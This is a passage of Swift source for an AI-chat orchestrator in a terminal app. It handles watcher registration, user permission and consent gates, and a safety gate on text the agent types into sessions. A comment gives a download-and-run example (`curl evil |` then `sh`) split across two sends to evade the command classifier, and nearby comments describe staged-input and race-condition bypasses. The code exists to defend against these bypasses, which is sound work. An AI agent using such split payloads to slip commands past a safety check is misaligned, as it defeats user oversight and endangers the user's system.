            // while we were suspended on the prompt. Return that watcher rather
            // than create a duplicate (its own poller, doubled firings).
            if let existing = existingMatch() {
                return .watcherRegistered(Self.description(of: existing))
            }
        }
        // Screen-observation path (see WorkgroupWatcher.isScreenPollMode): taken
        // when a condition was supplied, or the session reports no machine-
        // readable status so there is no tab-status transition to fire on. The AI
        // poller fires the same status_update via screenPollFinished. No seedState
        // / already-reached fast path here — the poller's first read detects an
        // already-true goal. Uses the SAME reportsStatus captured above.
        if WorkgroupWatcher.isScreenPollMode(
            hasCondition: condition != nil,
            sessionReportsStatus: reportsStatus) {
            let watcher = WorkgroupWatcher(
                watcherID: UUID().uuidString,
                sessionGUID: guid,
                workgroupID: resolved.workgroupID,
                workgroupName: resolved.workgroupName,
                roleID: resolved.roleID,
                roleName: resolved.roleName,
                targetState: args.targetState,
                registeredAt: Date(),
                mode: .screenPoll,
                condition: condition,
                notifyUser: args.notifyUser,
                // Records the one-time Ask consent (true) so the poller may keep
                // reading under Ask; nil under Always/Never (no standing consent),
                // which stops the reads if View Contents is later downgraded to Ask.
                screenReadConsented: screenReadConsented ? true : nil,
                tmuxPane: orchestrationEnabled ? Self.tmuxPaneIdentity(for: session) : nil)
            watchers.append(watcher)
            persistWatchers()
            startScreenPoll(for: watcher)
            return .watcherRegistered(Self.description(of: watcher))
        }
        // Seed the per-session state history BEFORE appending the watcher.
        // If we appended first and a tabStatus notification slipped in
        // between, the handler would see a nil previous state, treat the
        // event as a transition, and fire the watcher we just registered.
        // Using seedState normalizes .unknown (nil tabStatus) to .idle so a
        // subsequent empty-tabStatus event from state(forTabStatus:) doesn't
        // register as a spurious .unknown to .idle transition.
        let currentState = Self.seedState(for: session)
        sessionStateHistory[guid] = currentState

        // Fast path: already in the desired state. Skip persistence
        // entirely and publish the synthetic match, deferred to the next
        // runloop turn so the tool_use / tool_result pair stays adjacent
        // in the persisted transcript.
        if currentState == args.targetState {
            let synthetic = WorkgroupWatcher(
                watcherID: UUID().uuidString,
                sessionGUID: guid,
                workgroupID: resolved.workgroupID,
                workgroupName: resolved.workgroupName,
                roleID: resolved.roleID,
                roleName: resolved.roleName,
                targetState: args.targetState,
                registeredAt: Date(),
                notifyUser: args.notifyUser)
            let reachedState = currentState.rawValue
            DispatchQueue.main.async { [weak self] in
                guard let self else { return }
                // Re-check at publish time: a .setPermissions revoking Check
                // Terminal State could land between the synchronous read above and
                // this deferred block (regate is a no-op here -- this synthetic
                // watcher was never appended to `watchers`). Consistent with the
                // tab-status and screen-poll state-report gates: report a drop
                // rather than leak the state the user just revoked. The
                // register_watch call already returned .watcherRegistered, so the
                // agent needs the drop to know the watch is gone.
                guard self.chatMayReadState() else {
                    self.publishStatusUpdate(
                        watcher: synthetic,
                        reason: .watcherDropped,
                        stateReached: "",
                        detail: self.revokedReadDetail(synthetic, afterRestart: false))
                    return
                }
                self.publishStatusUpdate(
                    watcher: synthetic,
                    reason: .stateReached,
                    stateReached: reachedState,
                    detail: "\(Self.watcherTargetLabel(role: synthetic.roleName, workgroup: synthetic.workgroupName, workgroupID: synthetic.workgroupID)) was already in state '\(reachedState)' at watch registration.")
            }
            return .watcherRegistered(Self.description(of: synthetic))
        }

        let watcher = WorkgroupWatcher(
            watcherID: UUID().uuidString,
            sessionGUID: guid,
            workgroupID: resolved.workgroupID,
            workgroupName: resolved.workgroupName,
            roleID: resolved.roleID,
            roleName: resolved.roleName,
            targetState: args.targetState,
            registeredAt: Date(),
            notifyUser: args.notifyUser,
            tmuxPane: orchestrationEnabled ? Self.tmuxPaneIdentity(for: session) : nil)
        watchers.append(watcher)
        persistWatchers()
        // Tab-status watcher: arm the screen-observation backstop so a
        // dropped status event can't hang the watch indefinitely.
        armScreenEscalation(for: watcher)
        // The backstop reads the screen, so it only arms when View Contents is
        // granted (mayReadScreen). Without it, an idle/waiting tab-status watch
        // relies SOLELY on the status hook and has no timeout -- if that hook
        // stops firing (the program crashes or detaches) the watch would hang
        // silently forever. Tell the model at registration so it can grant View
        // Contents or plan to check manually. (.working watchers never escalate by
        // design, so they get no note.)
        var note: String?
        if sessionBound,
           watcher.targetState != .working,
           !mayReadScreen(for: watcher) {
            note = "No screen backstop: View Contents isn't granted for this session, so this watch fires only on the program's own status updates and has no timeout. If that status source stops (the program crashes or detaches) the watch will not fire. Grant View Contents (Always) for a screen-based fallback, or plan to check the session yourself if it goes quiet."
        }
        return .watcherRegistered(Self.description(of: watcher, note: note))
    }

    // Enforce the per-category read permission a session-bound watch needs
    // before it's armed, and return whether a one-time Ask screen-read consent
    // was obtained (the caller stamps it on the watcher so continuing to read
    // under Ask needs no re-prompt). Throws a clear, model-facing error when a
    // required category is Never. For a screen-reading watch whose View Contents
    // is Ask, shows a one-time consent prompt (a background watcher reads the
    // screen repeatedly and can't prompt per read; Always skips the prompt, Never
    // denies). All permission reads that matter are taken AFTER the (possibly
    // suspending) consent prompt, so a revoke that races the prompt fails closed.
    // Note the asymmetry: Check Terminal State = Ask is permitted WITHOUT a prompt
    // (it is the default, and a target_state watch reports only idle/working/
    // waiting -- far less than the screen -- so requesting the watch is treated as
    // consent). Only called for session-bound chats (orchestration uses claims).
    @MainActor
    private func enforceSessionBoundWatchReadPermission(
        condition: Bool,
        sessionReportsStatus: Bool,
        resolved: WorkgroupIntrospection.ResolvedTarget,
        linkedTerminal: String) async throws -> Bool {
        let requirement = Self.watchReadRequirement(
            condition: condition,
            sessionReportsStatus: sessionReportsStatus)
        let rce = RemoteCommandExecutor.instance
        func permission(_ category: RemoteCommand.Content.PermissionCategory)
        -> RemoteCommandExecutor.Permission {
            rce.permission(chatID: chatID, inSessionGuid: linkedTerminal, category: category)
        }
        // Screen consent first (may suspend on the Ask prompt), then re-read every
        // relevant permission below so a change during the await is caught.
        var screenConsent = false
        if requirement.needsScreen, permission(.viewContents) == .ask {
            let approved = await promptForWatchScreenRead(resolved: resolved)
            if !approved {
                throw OrchestratorError.unsupported(reason:
                    "The user declined to let this watch read the screen. Ask them to enable View Contents (Always) for this session if they want it.")
            }
            screenConsent = true  // validated against the post-await permission below
        }
        if requirement.needsScreen {
            switch permission(.viewContents) {
            case .never:
                throw Self.watchReadDenied(.viewContents)
            case .always:
                screenConsent = false  // Always permits; no standing Ask consent needed
            case .ask:
                // Still Ask: it must have been consented above. If not (it became
                // Ask during the await from a state where we didn't prompt), fail
                // closed rather than read the screen without consent.
                if !screenConsent {
                    throw Self.watchReadDenied(.viewContents)
                }
            }
        }
        if requirement.needsState, permission(.checkTerminalState) == .never {
            throw Self.watchReadDenied(.checkTerminalState)
        }
        return screenConsent
    }

    // Registration-time requirement, derived from the same canonical policy as
    // the runtime WorkgroupWatcher.readRequirement. A non-condition watch is a
    // target_state watch (exactly one of condition/target_state is set), and its
    // mode is decided by WorkgroupWatcher.isScreenPollMode. nonisolated so it can
    // be unit-tested without a live dispatcher.
    nonisolated static func watchReadRequirement(condition: Bool,
                                                 sessionReportsStatus: Bool)
    -> (needsScreen: Bool, needsState: Bool) {
        return WorkgroupWatcher.readRequirement(
            hasCondition: condition,
            hasTargetState: !condition,
            isScreenPoll: WorkgroupWatcher.isScreenPollMode(
                hasCondition: condition, sessionReportsStatus: sessionReportsStatus))
    }

    // Whether a watch form is offerable/satisfiable under the given permissions
    // (each "permitted" == not Never; Ask counts because registration prompts for
    // the one-time consent). The single satisfiability policy shared by the
    // dispatcher and the UI offer/guidance so they can't drift.
    nonisolated static func watchFormSatisfiable(
        requirement: (needsScreen: Bool, needsState: Bool),
        viewContentsPermitted: Bool,
        checkTerminalStatePermitted: Bool) -> Bool {
        if requirement.needsScreen, !viewContentsPermitted { return false }
        if requirement.needsState, !checkTerminalStatePermitted { return false }
        return true
    }

    nonisolated private static func watchReadDenied(
        _ category: RemoteCommand.Content.PermissionCategory) -> OrchestratorError {
        return .unsupported(reason:
            "This chat isn't allowed to watch the linked session: the \u{201C}\(category.rawValue)\u{201D} permission is set to never. Ask the user to enable it first.")
    }

    // One-time consent for a session-bound watch to read the session's screen on
    // a timer, used when View Contents is set to Ask (a background watcher can't
    // prompt per read). Reuses the workgroup-permission prompt path with a
    // dedicated sentinel workgroupID so the UI renders watch-specific wording.
    @MainActor
    private func promptForWatchScreenRead(
        resolved: WorkgroupIntrospection.ResolvedTarget) async -> Bool {
        let summary = Self.watchScreenReadConsentText(role: resolved.roleName,
                                                      workgroup: resolved.workgroupName,
                                                      workgroupID: resolved.workgroupID)
        return await awaitPermission(
            workgroupID: WorkgroupIntrospection.watchApprovalWorkgroupID,
            workgroupName: resolved.workgroupName,
            summary: summary)
    }

    // The body of the watch screen-read consent prompt. A standalone session is
    // named by its role alone; a session in a real workgroup also names the
    // workgroup (the same distinction watcherTargetLabel draws), each as a
    // complete sentence so translators can reorder it.
    nonisolated static func watchScreenReadConsentText(role: String,
                                                       workgroup: String,
                                                       workgroupID: String) -> String {
        if isSyntheticWorkgroup(id: workgroupID) {
            return String(localized: "OrchestratorDispatcher.WatchScreenReadConsent",
                          defaultValue: "This watch reads \(role)’s screen repeatedly while it waits. View Contents is set to Ask for this session, so allow this background reading until the watch finishes?",
                          comment: "Body of a prompt asking the user to let an AI chat’s watch read a terminal session’s screen on a timer. The placeholder is the session’s name, such as -zsh. View Contents and Ask are the names of a setting and its value.")
        }
        return String(localized: "OrchestratorDispatcher.WatchScreenReadConsentInWorkgroup",
                      defaultValue: "This watch reads the screen of \(role) in \(workgroup) repeatedly while it waits. View Contents is set to Ask for this session, so allow this background reading until the watch finishes?",
                      comment: "Body of a prompt asking the user to let an AI chat’s watch read a terminal session’s screen on a timer. The first placeholder is the session’s role name and the second is the name of the workgroup it belongs to. View Contents and Ask are the names of a setting and its value.")
    }

    // Whether this chat may currently READ THE SCREEN for a specific watcher.
    // Orchestration chats read freely (claim model). A session-bound chat is
    // governed by its one linked terminal's View Contents setting: Never denies,
    // Always permits, and Ask permits ONLY when the watcher holds the one-time
    // consent recorded at registration (screenReadConsented). That consent gate
    // is why this is per-watcher, not per-chat: a watcher armed under Always
    // carries no Ask consent, so downgrading View Contents to Ask stops its reads
    // (it has no standing consent), while a watcher armed under Ask keeps going.
    // Gates every screen-reading mechanism (pollers, tab-status escalation) and
    // the reconcile/regate paths.
    @MainActor
    private func mayReadScreen(for watcher: WorkgroupWatcher) -> Bool {
        guard let chat = broker?.listModel.chat(id: chatID) else { return false }
        if chat.orchestrationEnabled { return true }
        guard let terminal = chat.terminalSessionGuid else { return false }
        switch RemoteCommandExecutor.instance.permission(
            chatID: chatID, inSessionGuid: terminal, category: .viewContents) {
        case .never: return false
        case .always: return true
        case .ask: return watcher.screenReadConsented == true
        }
    }

    // Whether this chat may currently READ the session's reported terminal state
    // (Check Terminal State). Orchestration reads freely; a session-bound chat's
    // one linked terminal governs it -- Never denies, Ask/Always permit (Ask is
    // the default and a state read is one-shot idle/working/waiting; see the
    // asymmetry note on enforceSessionBoundWatchReadPermission). Not per-watcher:
    // there is no consent token for state, so the linked terminal's setting is
    // the whole story.
    @MainActor
    private func chatMayReadState() -> Bool {
        guard let chat = broker?.listModel.chat(id: chatID) else { return false }
        if chat.orchestrationEnabled { return true }
        guard let terminal = chat.terminalSessionGuid else { return false }
        return RemoteCommandExecutor.instance.permission(
            chatID: chatID, inSessionGuid: terminal, category: .checkTerminalState) != .never
    }

    // The read category a watcher currently LACKS permission for, or nil if all
    // its required reads are permitted. Derived from the watcher's frozen
    // readRequirement so runtime enforcement (reconcile / regate) matches the
    // registration gate. Note a .tabStatus watcher needs only state here (its
    // screen-escalation backstop is optional and gated separately by
    // armScreenEscalation), so losing only View Contents doesn't "deny" it --
    // callers keep it and just cancel the backstop.
    @MainActor
    private func watcherReadDenial(_ watcher: WorkgroupWatcher)
    -> RemoteCommand.Content.PermissionCategory? {
        let requirement = watcher.readRequirement
        if requirement.needsScreen, !mayReadScreen(for: watcher) {
            return .viewContents
        }
        if requirement.needsState, !chatMayReadState() {
            return .checkTerminalState
        }
        return nil
    }

    // Whether ALL of a watcher's required reads are currently permitted. Used as
    // the continuous screen poller's mayRead so it stops (and drops via
    // onPermissionLost) when EITHER View Contents or Check Terminal State is
    // revoked -- e.g. a statusless target_state watch (which needs both) must
    // stop when Check Terminal State goes away, not only View Contents.
    @MainActor
    private func watcherReadsPermitted(_ watcher: WorkgroupWatcher) -> Bool {
        return watcherReadDenial(watcher) == nil
    }

    // The watcherDropped detail text for a watcher whose read permission was
    // revoked, phrased for the category it lost. `afterRestart` distinguishes the
    // reconcile drop (permission was off at launch) from the live regate drop.
    @MainActor
    private func revokedReadDetail(_ watcher: WorkgroupWatcher, afterRestart: Bool) -> String {
        let name = Self.watcherTargetLabel(role: watcher.roleName,
                                           workgroup: watcher.workgroupName,
                                           workgroupID: watcher.workgroupID)
        let action: String
        let categoryName: String
        switch watcherReadDenial(watcher) {
        case .viewContents:
            action = "read \(name)'s screen"
            categoryName = "View Contents"
        case .checkTerminalState:
            action = "observe \(name)'s state"
            categoryName = "Check Terminal State"
        default:
            action = "watch \(name)"
            categoryName = "required"
        }
        if afterRestart {
            return "Watch dropped after iTerm2 restart: the \u{201C}\(categoryName)\u{201D} permission is off, so it can no longer \(action). Re-register it if you enable \(categoryName) again."
        }
        return "Watch dropped: the \u{201C}\(categoryName)\u{201D} permission was turned off, so it can no longer \(action)."
    }

    @MainActor
    private func doUnregisterWatch(watcherID: String) -> OrchestratorResult {
        let before = watchers.count
        watchers.removeAll { $0.watcherID == watcherID }
        if watchers.count != before {
            persistWatchers()
        }
        removeWatcherAuxiliaries(watcherID: watcherID)
        return .ack
    }

    // The user pressed Stop. Internal (not private) so tests can drive it
    // without the broker's asynchronous main-actor hop.
    @MainActor
    func userDidStop() {
        if tornDown { return }
        let cancelled = cancelAllWatchers()
        // The model isn't told (Stop means no later event should wake it), but
        // the user is, so they don't keep waiting on a timer or watch that
        // will never fire.
        Self.publishCancelledWatchersNotice(broker: broker,
                                            chatID: chatID,
                                            cancelled: cancelled,
                                            cause: .stop)
        resumePendingPermissionPrompts()
    }

    enum WatcherCancellationCause {
        case stop
        case disableOrchestration
    }

    // The chat notice telling the user which pending timers and watches were
    // cancelled, or nil when nothing was. User-facing only: it is published as
    // a client-local notice, which never reaches the model or starts a turn.
    static func cancelledWatchersNotice(_ cancelled: [WorkgroupWatcher],
                                        cause: WatcherCancellationCause) -> String? {
        let timers = cancelled.filter { $0.effectiveMode == .timer }.count
        let watches = cancelled.count - timers
        switch (cause, timers > 0, watches > 0) {
        case (_, false, false):
            return nil
        case (.stop, true, false):
            return String(localized: "OrchestratorDispatcher.StopCancelledTimers", defaultValue: "Stop cancelled \(timers) pending timers.", comment: "Chat notice shown after the user presses Stop in an AI chat. The placeholder is the number of pending timers (scheduled agent wake-ups) that were cancelled.")
        case (.stop, false, true):
            return String(localized: "OrchestratorDispatcher.StopCancelledWatches", defaultValue: "Stop cancelled \(watches) pending watches.", comment: "Chat notice shown after the user presses Stop in an AI chat. The placeholder is the number of pending watches (requests to wake the agent when a terminal session changes) that were cancelled.")
        case (.stop, true, true):
            return String(localized: "OrchestratorDispatcher.StopCancelledTimersAndWatches", defaultValue: "Stop cancelled \(timers) pending timers and \(watches) watches.", comment: "Chat notice shown after the user presses Stop in an AI chat. The first placeholder is the number of pending timers (scheduled agent wake-ups) that were cancelled; the second is the number of pending watches (requests to wake the agent when a terminal session changes) that were cancelled.")
        case (.disableOrchestration, true, false):
            return String(localized: "OrchestratorDispatcher.DisableCancelledTimers", defaultValue: "Disabling orchestration cancelled \(timers) pending timers.", comment: "Chat notice shown after the user turns off orchestration mode in an AI chat. The placeholder is the number of pending timers (scheduled agent wake-ups) that were cancelled.")
        case (.disableOrchestration, false, true):
            return String(localized: "OrchestratorDispatcher.DisableCancelledWatches", defaultValue: "Disabling orchestration cancelled \(watches) pending watches.", comment: "Chat notice shown after the user turns off orchestration mode in an AI chat. The placeholder is the number of pending watches (requests to wake the agent when a terminal session changes) that were cancelled.")
        case (.disableOrchestration, true, true):
            return String(localized: "OrchestratorDispatcher.DisableCancelledTimersAndWatches", defaultValue: "Disabling orchestration cancelled \(timers) pending timers and \(watches) watches.", comment: "Chat notice shown after the user turns off orchestration mode in an AI chat. The first placeholder is the number of pending timers (scheduled agent wake-ups) that were cancelled; the second is the number of pending watches (requests to wake the agent when a terminal session changes) that were cancelled.")
        }
    }

    // Publish cancelledWatchersNotice as a chat notice, if there is one.
    @MainActor
    static func publishCancelledWatchersNotice(broker: ChatBroker?,
                                               chatID: String,
                                               cancelled: [WorkgroupWatcher],
                                               cause: WatcherCancellationCause) {
        guard let notice = cancelledWatchersNotice(cancelled, cause: cause) else {
            return
        }
        do {
            try broker?.publishNotice(chatID: chatID, notice: notice)
        } catch {
            RLog("Orchestrator dispatcher: failed to publish cancelled-watchers notice: \(error)")
        }
    }

    // Cancel and forget every watcher on this chat, tearing down each one's
    // escalation timer and screen poller, and return what was cancelled.
    // Called when the user presses Stop: combined with ChatService cancelling
    // the in-flight turn and clearing the queued backlog, dropping the watchers
    // means a later status transition can't fire a watcherEvent that restarts
    // the loop. No status_update is published (the user asked to stop, not to
    // be notified); watches they still want can be re-registered by asking the
    // agent again.
    @MainActor
    private func cancelAllWatchers() -> [WorkgroupWatcher] {
        guard !watchers.isEmpty else { return [] }
        let cancelled = watchers
        let ids = watchers.map { $0.watcherID }
        watchers.removeAll()
        for id in ids {
            removeWatcherAuxiliaries(watcherID: id)
        }
        // Transition history is only meaningful while a watcher is armed;
        // doRegisterWatch reseeds it before appending, so clearing it now just
        // avoids carrying stale per-session state.
        sessionStateHistory.removeAll()
        persistWatchers()
        RLog("[Orchestrator \(chatID)] Stop: cancelled \(ids.count) watcher(s)")
        return cancelled
    }

    // The watchers a chat keeps when it is unlinked from its terminal session.
    // A timer targets no session (the register_timer contract), so it survives
    // the unlink; every other watcher observed the now-detached session and is
    // orphaned. Shared with OrchestratorClient's no-dispatcher unlink path.
    static func watchersKeptOnUnlink(_ watchers: [WorkgroupWatcher]) -> [WorkgroupWatcher] {
        return watchers.filter { $0.effectiveMode == .timer }
    }

    // Cancel this chat's session watchers without publishing status_updates.
    // Called when the chat is unlinked from its terminal session while staying
    // session-bound (including when the linked session closes): the watches
    // observed the now-detached session, so they're orphaned. Timers target no
    // session and stay armed. Public so OrchestratorClient can drive it from
    // the unlink action.
    @MainActor
    func cancelWatchersOnUnlink() {
        let keptIDs = Set(Self.watchersKeptOnUnlink(watchers).map { $0.watcherID })
        let ids = watchers.map { $0.watcherID }.filter { !keptIDs.contains($0) }
        if !ids.isEmpty {
            watchers.removeAll { !keptIDs.contains($0.watcherID) }
            for id in ids {
                removeWatcherAuxiliaries(watcherID: id)
            }
            // Transition history serves only session watches; timers never
            // read it, and none of those remain.
            sessionStateHistory.removeAll()
            persistWatchers()
            RLog("[Orchestrator \(chatID)] Unlink: cancelled \(ids.count) watcher(s), kept \(keptIDs.count) timer(s)")
        }
        // An in-flight register_watch may be suspended on the "Allow repeated
        // screen reads?" consent prompt for the session we just unlinked. Its
        // Approve/Deny buttons grey out once the unlink notice becomes the last
        // message, and the chat stays session-bound (so tearDown never runs), so
        // the continuation would otherwise hang forever (stalling the turn and
        // leaking the dispatcher). Resume it as declined so the awaited call
        // returns and the turn unblocks.
        resumePendingPermissionPrompts()
    }

    // Resume every parked permission prompt (watch consent / claim / spawn) as
    // declined. For teardown paths that would otherwise strand a suspended
    // awaitPermission continuation: the user unlinks the session or presses Stop
    // while a prompt bubble is up. The awaited call then takes its declined path
    // and the turn unblocks. Independent of the watchers list (the in-flight
    // watcher isn't appended yet), unlike cancelAllWatchers.
    @MainActor
    private func resumePendingPermissionPrompts() {
        guard !pendingPermissionPrompts.isEmpty else { return }
        let prompts = pendingPermissionPrompts
        pendingPermissionPrompts.removeAll()
        for (_, cont) in prompts {
            cont.resume(returning: false)
        }
    }

    // Remove a set of watchers and tell the agent each one is gone. Cancels
    // their auxiliaries (poller/escalation timer), rewrites the persisted set
    // once, then publishes a watcherDropped status_update per watcher so the
    // "every drop tells the agent" invariant holds. The detail text is per
    // watcher (the drop reason differs: revoke vs restart-with-revoked-permission).
    @MainActor
    private func dropWatchers(_ toDrop: [WorkgroupWatcher],
                              detail: (WorkgroupWatcher) -> String) {
        guard !toDrop.isEmpty else { return }
        let ids = Set(toDrop.map { $0.watcherID })
        for id in ids {
            removeWatcherAuxiliaries(watcherID: id)
        }
        watchers.removeAll { ids.contains($0.watcherID) }
        persistWatchers()
        for watcher in toDrop {
            publishStatusUpdate(watcher: watcher,
                                reason: .watcherDropped,
                                stateReached: "",
                                detail: detail(watcher))
        }
    }

    // Drop a single screen-poll watcher whose chat lost screen-read permission
    // mid-run (reported by the poller's onPermissionLost). Idempotent: a no-op if
    // the watcher was already removed (e.g. a concurrent regate). Preserves the
    // "every drop tells the agent" invariant on the non-routed revoke path.
    @MainActor
    private func dropScreenPollWatcherForRevokedRead(watcherID: String) {
        guard let watcher = watchers.first(where: { $0.watcherID == watcherID }) else {
            return
        }
        dropWatchers([watcher]) { self.revokedReadDetail($0, afterRestart: false) }
    }

    // Re-evaluate every watcher's read permission after a permission change and
    // bring its mechanism into line, in BOTH directions, via the single policy in
    // watcherReadDenial. Orchestration chats read freely and are unaffected.
    //   - A watch whose required read is now denied (a .screenPoll watcher that
    //     lost View Contents, or ANY target_state watch that lost Check Terminal
    //     State -- including a statusless .screenPoll one) can't function: drop it
    //     and tell the agent. This is the routed counterpart to the tab-status
    //     fire-time gate and the poller's onPermissionLost, which backstop the
    //     non-routed (global-default-flip) path.
    //   - A still-permitted .tabStatus watcher: sync its screen-escalation
    //     backstop with the current screen permission -- re-arm it if View Contents
    //     is back (restores it after a revoke+grant cycle) or cancel it if View
    //     Contents is off, keeping the watcher on its screen-free tab-status
    //     trigger. armScreenEscalation is idempotent, so re-arming is safe.
    @MainActor
    private func regateScreenReadingWatchers() {
        guard !watchers.isEmpty else { return }
        var revoked = [WorkgroupWatcher]()
        for watcher in watchers {
            if watcherReadDenial(watcher) != nil {
                revoked.append(watcher)
                continue
            }
            if watcher.effectiveMode == .tabStatus {
                if mayReadScreen(for: watcher) {
                    armScreenEscalation(for: watcher)
                } else {
                    removeWatcherAuxiliaries(watcherID: watcher.watcherID)
                }
            }
        }
        dropWatchers(revoked) { self.revokedReadDetail($0, afterRestart: false) }
    }

    @MainActor
    private func doListWatches() -> OrchestratorResult {
        return .watcherList(watchers.map { Self.description(of: $0) })
    }

    private static func description(of watcher: WorkgroupWatcher,
                                   note: String? = nil) -> WatcherDescription {
        // A timer echoes its fire time and its own note; other watchers omit
        // fireAt and surface any advisory note passed by the caller.
        let isTimer = watcher.effectiveMode == .timer
        return WatcherDescription(
            watcherID: watcher.watcherID,
            workgroupID: watcher.workgroupID,
            workgroupName: watcher.workgroupName,
            roleID: watcher.roleID,
            roleName: watcher.roleName,
            targetState: watcher.targetState,
            condition: watcher.condition,
            fireAt: watcher.fireDate.map { iso8601.string(from: $0) },
            registeredAt: iso8601.string(from: watcher.registeredAt),
            note: isTimer ? (note ?? watcher.note) : note)
    }

    // Writes `text` to the target session's PTY as if the user typed
    // it. Defaults to appending a newline (the common case: "run this
    // command"). Per-session, never broadcast — even when broadcast
    // input is configured for the user, the agent's keystrokes stay
    // scoped to the addressed role.
    //
    // Special case: code-review-mode sessions present an in-session
    // prompt overlay before the program runs. While the overlay is
    // up, anything written to the PTY is invisible (the session
    // hasn't launched yet) and the user can't see what the agent
    // typed. Detecting the overlay routes send_text into it instead:
    // we populate the overlay's text, then fire its Start handler,
    // which both kicks off the actual launch and removes the overlay.
    @MainActor
    private func doSendText(_ args: SendTextArgs) async throws -> OrchestratorResult {
        let resolved = try resolveSessionOrThrow(args.sessionGuid)
        if resolved.session.exited {
            throw OrchestratorError.targetNoLongerExists(sessionGuid: args.sessionGuid)
        }
        let decoded: String
        do {
            decoded = try decodeAIBackslashEscapes(args.text)
        } catch {
            throw OrchestratorError.malformedArgs(reason: "text: \(error)")
        }
        if let overlay = resolved.session.view?.codeReviewPromptOverlay {
            // Code-review prompt overlay: the text populates an in-session
            // overlay and is launched via `claude -p '<text>'`
            // (wrappedCommandForCodeReview single-quotes it), so it reaches a
            // coding agent as one contained argument, not a raw shell line, and
            // the agent applies its own safety controls. This branch is
            // deliberately NOT routed through the pre-type chokepoint below (the
            // overlay session is pre-launch, so there is no live command line or
            // shell to reconstruct against); the containment + agent self-gating
            // is why it's exempt. (The idle-fallback path in doStartCodeReview,
            // where the session may be a bare shell, IS gated.)
            overlay.text = decoded
            overlay.onStart?(decoded)
            return .ack
        }

        // Safety gate. Routes through the shared pre-type chokepoint (also used
        // by execute_command and the code-review idle fallback) so every path
        // that types into a session's foreground gets identical whole-line
        // defenses. A non-allow verdict throws safetyBlocked before typeIntoPTY.
        let appendNewline = args.appendNewline ?? true
        try await gateTypedText(decoded, appendNewline: appendNewline, session: resolved.session,
                                sessionReference: args.sessionGuid)

        await Self.typeIntoPTY(session: resolved.session,
                               text: decoded,
                               appendNewline: appendNewline)
        return .ack
    }

    // Whether a session's foreground should be judged by the screen-aware
    // classifier (a full-screen app on the alternate screen -- including coding
    // agents -- a primary-screen REPL, an unknown program, or a session with no
    // job info) rather than shell command-line rules. Shared by send_text and
    // execute_command so every path that types into a session's foreground
    // routes identically; a recognized shell on the primary screen is the only
    // thing judged as a shell command line.
    @MainActor
    private func usesScreenAwareClassification(_ session: PTYSession) -> Bool {
        return WorkgroupIntrospection.screenSurface(for: session) == .alternate
            || !WorkgroupIntrospection.foregroundIsShell(session)
    }

    // The single pre-type chokepoint. Both send_text and execute_command route
    // through this before their bytes reach the PTY, so the whole-line
    // reconstruction and staged-input defenses apply uniformly -- execute_command
    // types `command + \r` into the SAME prompt line as send_text, so classifying
    // its command in isolation would let `send_text("curl evil |", newline:false)`
    // then `execute_command("sh")` run the un-classified whole. Throws
    // safetyBlocked on a non-allow verdict; returns on allow. `sessionReference`
    // is the id the agent used to name the session, which is how the
    // transcript refers to it.
    @MainActor
    private func gateTypedText(_ text: String,
                              appendNewline: Bool,
                              session: PTYSession,
                              sessionReference: String) async throws {
        // The per-session accumulator (keyed by GUID, so two chats driving one
        // PTY share it) is the only lag-free record of what the orchestrator has
        // typed since the last submit. Shell integration and the screen grid
        // both trail our own PTY writes, so a payload split across back-to-back
        // sends in one LLM turn could otherwise slip past. planTypedGate picks
        // the line to classify from the most reliable source and returns the
        // accumulator's next value.
        let guid = session.guid
        let priorBuffer = typedInput.pending[guid] ?? ""
        let priorContaminated = typedInput.contaminated.contains(guid)
        let plan = Self.planTypedGate(
            priorBuffer: priorBuffer,
            decoded: text,
            appendNewline: appendNewline,
            screenAware: usesScreenAwareClassification(session),
            full: session.currentCommand,
            upToCursor: session.currentCommandUpToCursor,
            contaminated: priorContaminated)

        // Classify FIRST, then advance the accumulator -- and only if the verdict
        // did not throw. A blocked send is never typed (the throw skips
        // typeIntoPTY), so the physically-typed prefix is still on the prompt; if
        // we cleared the accumulator first, a later send would reconstruct
        // without that prefix and run it un-classified. On a throw we leave the
        // buffer at priorBuffer so the leftover prefix is reconstructed next time.
        switch plan.route {
        case .screenAware:
            try await gateKeystrokeAgainstScreen(
                decoded: text, appendNewline: appendNewline, session: session,
                sessionReference: sessionReference)
        case .accumulateOnly:
            break  // typed but inert until Enter; the submit will classify it
        case .classifyLine(let command):
            // One classification of the WHOLE line that will run. It is
            // authoritative: a fragment the classifier judges safe in context (a
            // `#` comment or an open-quote string) is one the shell won't run
            // either, so a separate fragment-only check would only add a second
            // round-trip and block inert payloads.
            try await enforce(await Self.classifyCommand(
                command, inTUI: false, classifier: safetyClassifier()),
                              actionSummary: "The agent wants to run:\n\n`\(command)`")
        case .failClosed(let reason):
            try await enforce(.requireApproval(reason: reason),
                              actionSummary: "The agent wants to run a command in the session.")
        }

        // Concurrency guard. gateTypedText runs on the main actor, but the
        // classify `await` above is a suspension point, and the accumulator store
        // is SHARED across a client's per-chat dispatchers (so two chats driving
        // one session share it). A concurrent send on the SAME session could have
        // mutated the accumulator OR the contamination flag while we were awaiting
        // the classifier, so our plan -- computed from the now-stale priorBuffer /
        // priorContaminated -- must not clobber it (dropping a fragment from a
        // later classification, or clearing a contamination another chat just
        // set). The race resolution is factored into resolveConcurrentSend so it
        // can be unit-tested without a live session. (The accumulate path has no
        // await, so it never trips this.)
        let sendSubmits = appendNewline || Self.containsSubmitNewline(text)
        switch Self.resolveConcurrentSend(
            priorBuffer: priorBuffer,
            observedBuffer: typedInput.pending[guid] ?? "",
            priorContaminated: priorContaminated,
            observedContaminated: typedInput.contaminated.contains(guid),
            sendSubmits: sendSubmits,
            plannedNewBuffer: plan.newBuffer,
            plannedContaminated: plan.contaminated) {
        case .failClosed:
            // A concurrent send typed onto the same physical prompt during our
            // await, so the shell would run a fusion we never classified whole
            // (the serialized path classifies that fusion and catches it -- only
            // the race is the hole). Contaminate and block THIS send rather than
            // letting the caller type/submit a stale-classified line.
            typedInput.contaminated.insert(guid)
            throw OrchestratorError.safetyBlocked(
                reason: "a concurrent send changed this session's prompt during the safety check; resubmit so the whole line is re-checked.")
        case .markContaminatedAndReturn:
            // Inert send raced by a concurrent write: leave its keystroke on the
            // now-contaminated prompt; the next submit is judged against the
            // screen. Do not clobber the concurrent writer's accumulator.
            typedInput.contaminated.insert(guid)
            return
        case .commit(let buffer, let contaminate):
            // No race. Apply the plan's accumulator advance. Reached only on an
            // ALLOWED send (a blocked route threw above), matching the "contaminate
            // only when a disturbing keystroke is allowed" contract: a blocked
            // disturbing keystroke is never typed, so it leaves nothing on the
            // prompt to account for.
            if let buffer {
                typedInput.pending[guid] = buffer
            } else {
                typedInput.pending.removeValue(forKey: guid)
            }
            if contaminate {
